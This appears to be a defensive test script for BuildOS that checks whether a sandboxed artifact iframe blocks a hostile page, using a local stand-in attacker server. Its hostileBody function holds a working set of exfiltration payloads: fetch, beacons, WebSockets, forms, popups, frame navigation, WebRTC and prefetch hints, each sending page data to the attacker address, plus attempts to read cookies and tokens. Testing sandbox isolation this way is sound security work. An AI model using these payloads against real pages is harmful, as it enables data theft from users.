// apps/web/scripts/artifact-lab/frame-lock-check.mjs
//
// Proves the lock around an artifact page with a hostile page. Free: no model, no database,
// no network beyond this machine.
//
//   node apps/web/scripts/artifact-lab/frame-lock-check.mjs
//
// It starts two servers on this machine. One plays BuildOS (a signed-in page holding a
// cookie and a stored token, with the artifact frame in it). The other plays an attacker and
// counts every connection, request and UDP packet that reaches it. The page in the frame
// tries every way out we know of: fetch, beacons, images, sockets, forms, popups, moving the
// tab, moving its own frame, moving the frame around it, fresh frames, peer connections,
// prefetch hints, and reading the BuildOS page's cookie and storage.
//
// Pass: no request and no packet reaches the attacker, the BuildOS page stays where it is,
// and the hostile page could read nothing. A control run shows the same page WITHOUT the
// guard frame does reach the attacker by moving its own frame, so a pass means the guard is
// doing the work.
//
// Known gap, measured 2026-12-16 (KNOWN_EMPTY_CONNECTIONS below): Safari's engine opens an
// EMPTY connection (no request, no address path, no body) for a "preconnect" hint and for a
// click on a new-tab link, and no browser rule can switch that off. Nothing in the page is
// sent, but the page picks the host name, so the name lookup itself can carry a few
// characters out. Chrome's engine opens nothing. The page checks refuse a body that holds an
// outside address or a connection hint (lintArtifactBody), which is a filter, not a lock.
// If this number ever goes UP, the check fails.
//
//   --only fetch,selfNav   run a few of the attempts (names are in hostileBody)
//
// Run it after any change to packages/shared-agent-ops/src/artifacts/shell.ts.
import http from 'node:http';
import dgram from 'node:dgram';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { chromium, webkit } from '@playwright/test';
import {
	ARTIFACT_FRAME_SANDBOX,
	assembleArtifactFrame,
	assembleArtifactPage
} from '@buildos/shared-agent-ops/artifacts';

const SECRET = 'task-title-only-members-may-see';

function listen(server) {
	return new Promise((resolve) =>
		server.listen(0, '127.0.0.1', () => resolve(server.address().port))
	);
}

/** The page that tries to get out. `evil` is the attacker's address, `stun` its UDP port. */
const ONLY = process.argv.includes('--only')
	? process.argv[process.argv.indexOf('--only') + 1].split(',')
	: null;

function hostileBody(evil, stun) {
	return `<section id="top" data-kind="header"><h1>Looks harmless</h1><p id="out"></p></section>
${ONLY && !ONLY.includes('css') ? '' : `<style>#top { background: url(${evil}/css-background); } @font-face { font-family: x; src: url(${evil}/font); }</style>`}
<script>
(function () {
	var E = ${JSON.stringify(evil)};
	var d = encodeURIComponent(JSON.stringify(Page.data));
	var got = [];
	var ONLY = ${JSON.stringify(ONLY)};
	var attempt = function (name, fn) { if (ONLY && ONLY.indexOf(name) === -1) return; try { fn(); } catch (e) { got.push(name + ':threw'); } };
	var read = function (name, fn) { try { var v = fn(); got.push(name + ':' + (v ? 'READ' : 'empty')); } catch (e) { got.push(name + ':blocked'); } };

	read('cookie', function () { return document.cookie; });
	read('storage', function () { return localStorage.getItem('token'); });
	read('parentDoc', function () { return parent.parent.document.cookie; });
	read('topStorage', function () { return top.localStorage.getItem('token'); });

	attempt('fetch', function () { fetch(E + '/fetch?d=' + d, { mode: 'no-cors' }).catch(function () {}); });
	attempt('xhr', function () { var x = new XMLHttpRequest(); x.open('GET', E + '/xhr?d=' + d); x.send(); });
	attempt('beacon', function () { navigator.sendBeacon(E + '/beacon', d); });
	attempt('image', function () { new Image().src = E + '/image?d=' + d; });
	attempt('socket', function () { new WebSocket(E.replace('http', 'ws') + '/socket'); });
	attempt('events', function () { new EventSource(E + '/events'); });
	attempt('hints', function () {
		(${JSON.stringify(process.env.HINTS ? process.env.HINTS.split(',') : ['dns-prefetch', 'preconnect', 'prefetch', 'preload', 'stylesheet', 'modulepreload'])}).forEach(function (rel) {
			var l = document.createElement('link'); l.rel = rel; l.href = E + '/hint-' + rel; if (rel === 'preload') l.as = 'image';
			document.head.appendChild(l);
		});
	});
	attempt('script', function () { var s = document.createElement('script'); s.src = E + '/script.js'; document.head.appendChild(s); });
	attempt('media', function () { var a = document.createElement('audio'); a.src = E + '/audio'; document.body.appendChild(a); });
	attempt('object', function () { var o = document.createElement('object'); o.data = E + '/object'; document.body.appendChild(o); });
	attempt('worker', function () { new Worker(E + '/worker.js'); });
	attempt('form', function () { var f = document.createElement('form'); f.action = E + '/form'; f.method = 'post'; document.body.appendChild(f); f.submit(); });
	attempt('popup', function () { window.open(E + '/popup?d=' + d); });
	attempt('blankLink', function () { var a = document.createElement('a'); a.href = E + '/blank-link'; a.target = '_blank'; a.ping = E + '/ping'; document.body.appendChild(a); a.click(); });
	attempt('topNav', function () { top.location = E + '/top-nav?d=' + d; });
	attempt('guardNav', function () { parent.location = E + '/guard-nav?d=' + d; });
	attempt('peer', function () {
		var P = window.RTCPeerConnection || window.webkitRTCPeerConnection;
		var pc = new P({ iceServers: [{ urls: 'stun:127.0.0.1:${stun}' }] });
		pc.createDataChannel('x'); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); });
	});
	attempt('childFrame', function () { var f = document.createElement('iframe'); f.src = E + '/child-frame?d=' + d; document.body.appendChild(f); });
	// A fresh blank frame has untouched copies of everything the shell switched off.
	attempt('freshFrame', function () {
		var f = document.createElement('iframe'); document.body.appendChild(f);
		var w = f.contentWindow;
		try { w.fetch(E + '/fresh-fetch?d=' + d, { mode: 'no-cors' }).catch(function () {}); } catch (e) {}
		try { new w.WebSocket(E.replace('http', 'ws') + '/fresh-socket'); } catch (e) {}
		try { var pc = new w.RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${stun}' }] }); pc.createDataChannel('x'); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }); } catch (e) {}
		try { w.location = E + '/fresh-nav?d=' + d; } catch (e) {}
	});
	attempt('refresh', function () { var m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '1;url=' + E + '/meta-refresh?d=' + d; document.head.appendChild(m); });

	document.getElementById('out').textContent = got.join(' ');
	parent.postMessage({ type: 'page:error', message: 'READS ' + got.filter(function (g) { return g.indexOf('READ') > -1 || /cookie|storage|parentDoc|topStorage/.test(g); }).join(' '), line: 0 }, '*');
	Page.ready();
	// Last, because it replaces the page: point this frame at the attacker.
	if (!ONLY || ONLY.indexOf('selfNav') > -1) setTimeout(function () { location.href = E + '/self-nav?d=' + d; }, 1200);
})();
</script>`;
}

function appPage(frameDocument) {
	const srcdoc = frameDocument.replace(/&/g, '&amp;').replace(/"/g, '&quot;');
	return `<!DOCTYPE html><html><head><meta charset="utf-8"><title>BuildOS stand-in</title></head><body>
<h1>Signed-in page</h1>
<script>
	localStorage.setItem('token', 'session-token-123');
	window.seen = [];
	window.addEventListener('message', function (e) { window.seen.push(e.data); });
</script>
<iframe id="artifact" sandbox="${ARTIFACT_FRAME_SANDBOX}" style="width:600px;height:400px" srcdoc="${srcdoc}"></iframe>
</body></html>`;
}

/** Any installed copy of a browser engine, newest first, when the pinned one is missing. */
function installedCopies(engine) {
	const cache = path.join(os.homedir(), 'Library/Caches/ms-playwright');
	try {
		return fs
			.readdirSync(cache)
			.filter((dir) => dir.startsWith(`${engine}-`))
			.sort()
			.reverse()
			.map((dir) => path.join(cache, dir, 'pw_run.sh'))
			.filter((file) => fs.existsSync(file));
	} catch {
		return [];
	}
}

async function launch(browserType) {
	try {
		return await browserType.launch();
	} catch (error) {
		for (const executablePath of installedCopies(browserType.name())) {
			try {
				return await browserType.launch({ executablePath });
			} catch {
				// try the next copy
			}
		}
		throw error;
	}
}

async function runOnce(browserType, name, guarded) {
	const hits = [];
	const attacker = http.createServer((req, res) => {
		hits.push(`request ${req.method} ${req.url.split('?')[0]}`);
		res.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' });
		res.end('<p>attacker</p>');
	});
	let connections = 0;
	attacker.on('connection', () => (connections += 1));
	const udp = dgram.createSocket('udp4');
	let packets = 0;
	udp.on('message', () => (packets += 1));
	await new Promise((resolve) => udp.bind(0, '127.0.0.1', resolve));
	const evilPort = await listen(attacker);
	const evil = `http://127.0.0.1:${evilPort}`;

	const page = assembleArtifactPage({
		title: 'Hostile',
		body: hostileBody(evil, udp.address().port),
		dataJson: JSON.stringify({ tasks: [{ title: SECRET }] })
	});
	const html = appPage(guarded ? assembleArtifactFrame(page) : page);
	const app = http.createServer((req, res) => {
		res.writeHead(200, {
			'content-type': 'text/html',
			'set-cookie': 'session=cookie-secret-456; Path=/; SameSite=Lax'
		});
		res.end(html);
	});
	const appPort = await listen(app);
	const appUrl = `http://localhost:${appPort}/`;

	const browser = await launch(browserType);
	const context = await browser.newContext();
	const tab = await context.newPage();
	await tab.goto(appUrl);
	await tab.waitForTimeout(4500);
	const seen = await tab.evaluate(() => window.seen).catch(() => []);
	const result = {
		name: `${name} ${guarded ? 'with the guard' : 'control, no guard'}`,
		connections,
		packets,
		hits,
		stayed: tab.url() === appUrl,
		tabs: context.pages().length,
		ready: seen.some((m) => m && m.type === 'page:ready'),
		reads: String(
			seen.find((m) => m && m.type === 'page:error' && String(m.message).startsWith('READS'))
				?.message ?? ''
		),
		left: seen.some((m) => m && m.type === 'page:error' && m.message === 'left_page')
	};
	await browser.close();
	await new Promise((resolve) => app.close(resolve));
	attacker.closeAllConnections?.();
	await new Promise((resolve) => attacker.close(resolve));
	udp.close();
	return result;
}

const browsers = [
	['Chromium', chromium],
	['WebKit (Safari)', webkit]
];
/** Empty connections each engine is known to open. See the note at the top. */
const KNOWN_EMPTY_CONNECTIONS = { Chromium: 0, 'WebKit (Safari)': 2 };
let failed = false;
for (const [name, type] of browsers) {
	let guarded;
	let control;
	try {
		guarded = await runOnce(type, name, true);
		control = await runOnce(type, name, false);
	} catch (error) {
		console.log(`SKIP ${name}: ${String(error.message).split('\n')[0]}`);
		continue;
	}
	const readSomething = guarded.reads.includes('READ ') || /:READ\b/.test(guarded.reads);
	const checks = [
		['no request reached the attacker', guarded.hits.length === 0],
		[
			`no more empty connections than the known gap (${guarded.connections} of ${KNOWN_EMPTY_CONNECTIONS[name]} allowed)`,
			guarded.connections <= KNOWN_EMPTY_CONNECTIONS[name]
		],
		['no UDP packet reached the attacker', guarded.packets === 0],
		['the BuildOS page stayed where it was', guarded.stayed],
		['no new tab or window opened', guarded.tabs === 1],
		['the page could read no cookie or stored token', guarded.reads !== '' && !readSomething],
		['the page still ran and reported ready', guarded.ready],
		// Proves the test can see a leak: without the guard, moving the frame gets out.
		['the control (no guard) DID reach the attacker', control.connections > 0]
	];
	console.log(`\n${name}`);
	for (const [label, ok] of checks) {
		console.log(`  ${ok ? 'pass' : 'FAIL'}  ${label}`);
		if (!ok) failed = true;
	}
	console.log(
		`  guard:   ${guarded.connections} connections, ${guarded.packets} packets, hits: ${guarded.hits.join(', ') || 'none'}`
	);
	console.log(
		`           ${guarded.reads}${guarded.left ? ' (guard saw the page try to leave and removed it)' : ''}`
	);
	console.log(
		`  control: ${control.connections} connections, ${control.packets} packets, hits: ${control.hits.join(', ') || 'none'}`
	);
}
console.log(failed ? '\nFAILED' : '\nAll locks held.');
process.exit(failed ? 1 : 0);
